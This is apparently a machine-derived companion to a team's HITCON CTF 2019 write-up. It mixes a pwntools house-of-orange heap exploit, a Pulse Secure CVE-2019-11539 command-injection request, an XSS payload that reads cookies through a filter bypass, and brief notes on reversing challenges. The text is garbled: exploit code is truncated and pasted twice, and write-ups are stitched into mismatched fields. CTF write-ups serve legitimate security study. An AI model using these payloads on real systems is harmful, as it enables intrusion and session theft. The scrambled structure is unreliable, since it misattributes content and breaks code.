# HITCON CTF 2019 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-93C93F6E2E0C546C`
> Repository: r3kapig/writeup
> Original path: 20191018-hitcon-quals/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20191018-hitcon-quals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 20191018 Hitcon Quals
**Difficulty:** 

## Description

def house_of_orange(head_addr, system_addr, io_list_all): payload = b'/bin/sh\x00' payload = payload + p64(0x61) + p64(0) + p64(io_list_all - 16) payload = payload + p64(0) + p64(1) + p64(0) * 9 + p64(system_addr) + p64(0) * 4 payload = payload + p64(head_addr + 18 * 8) + p64(2) + p64(3) + p64(0) + \ p64(0xffffffffffffffff) + p64(0) * 2 + p64(head_addr + 12 * 8) return payload orig_attach = gdb.attach def gdb_attach(*args, kwargs): if DEBUG: orig_attach(*args, kwargs) gdb.attach = gdb_attach def cmd(f): def wrapped_cmd(*args, kwargs): p.ru('>>> ') f(*args, kwargs) return wrapped_cmd @cmd def insert(idx, content): p.sl('i {} {}'.format(idx, content)) @cmd def cut(idx, count): p.sl('c {} {}'.format(idx, count)) @cmd def new_tab(): p.sl('n') @cmd def switch(to): p.sl('s {}'.format(to)) @cmd def paste(idx): p.sl('p {}'.format(idx)) @cmd def replace(idx, length, c): p.sl('r {} {} {}'.format(i

## Concept

def house_of_orange(head_addr, system_addr, io_list_all): payload = b'/bin/sh\x00' payload = payload + p64(0x61) + p64(0) + p64(io_list_all - 16) payload = payload + p64(0) + p64(1) + p64(0) * 9 + p64(system_addr) + p64(0) * 4 payload = payload + p64(head_addr + 18 * 8) + p64(2) + p64(3) + p64(0) + \ p64(0xffffffffffffffff) + p64(0) * 2 + p64(head_addr + 12 * 8) return payload orig_attach = gdb.attach def gdb_attach(*args, kwargs): if DEBUG: orig_attach(*args, kwargs) gdb.attach = gdb_attach def cmd(f): def wrapped_cmd(*args, kwargs): p.ru('>>> ') f(*args, kwargs) return wrapped_cmd @cmd def insert(idx, content): p.sl('i {} {}'.format(idx, content)) @cmd def cut(idx, count): p.sl('c {} {}'.format(idx, count)) @cmd def new_tab(): p.sl('n') @cmd def switch(to): p.sl('s {}'.format(to)) @cmd def paste(idx): p.sl('p {}'.format(idx)) @cmd def replace(idx, length, c): p.sl('r {} {} {}'.format(i

## Objective

Reproduce the documented solution for HITCON CTF 2019 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Virtual Public Network [183pts]
- Bounty Pl33z [255pts]
- EmojiVM [187pts]

## Tools

python, pwntools, gdb, file, pycryptodome

## Phases

### analysis: Virtual Public Network [183pts]

http://blog.orange.tw/2019/09/attacking-ssl-vpn-part-3-golden-pulse-secure-rce-chain.html CVE-2019-11539 Use \x2a instead of $

Documented artifact:
GET /cgi-bin/diag.cgi?options=-r$x%3d"bash+-c+\"/\x2aREAD_FLAG\x2a\"",system$x%23+2>./tmp/cmn.thtml+<&tpl=cmn HTTP/1.1

### analysis: Bounty Pl33z [255pts]

After searching, we found that --> can be used as a SingleLineComment: https://stackoverflow.com/a/18638833 But \n and \r are filtered. After reading ECMA-262, we found other line terminators: http://www.ecma-international.org/ecma-262/6.0/#sec-line-terminators So the final payload:

Documented artifact:
http://{target_ip}/fd.php?q=pupiles。qwer。design/?"%2beval(atob(`ZG9jdW1lbnQuY29va2ll`))%E2%80%A8-->

### analysis: EmojiVM [187pts]

A challenge of vm_re.The Data Struct is a tree like this. struct <REDACTED_FLAG> // left->value value value we can use emoji(4byte) to specify the appropriate operation（ node->idx corresponding to emoji_value) or use emoji to get a num in stack(0~10 , also by node->idx). If you want to get a num which more than 10, you can pushu some num(0~9) in stack and use add/multi/sub. The correspondence between the opcode and the operand is in

Documented artifact:
### Core Dumb [242pts]

There are five encrypted shellcodes in the file, decrypt these shellcodes with `shellcode[i] ^= key[i%4]`. At the beginning of main function, proc init five key and encrypt shellcode,use idapython decrypt shellcode and we can found five function.These functions constrain the flag,`flag[0:10]`:`flag[i] ^= (key[i%4] - 7)`,`flag[10:18]` is similar to TEA,`flag[18:36]` is base64,`flag[36:48]` is similar to rc4,`flag[48:52]` is a hash function, reverse the first four function and exhaustive search the last four bytes to get the flag.

### EV3 Arm [221pts]

The lsm assembly can be retrieved by [lms-hacker-tools](https://github.com/ev3dev/lms-hacker-tools/tree/master/EV3).
Dump all calls in which certain parameters represent motor, power, and angle.
Watch the video given in the problem description, and then we can know how these combinations of parameters work.
Simulate the car by hand to get the flag.

### Suicune [305pts]

A challenge similar with Counting in googlectf. The encryption are implemented with l

**Expected:** ## pwn

### EmojiiiVM [236pts]

## Source

- Repository: `r3kapig/writeup`
- Path: `20191018-hitcon-quals/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20191018-hitcon-quals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
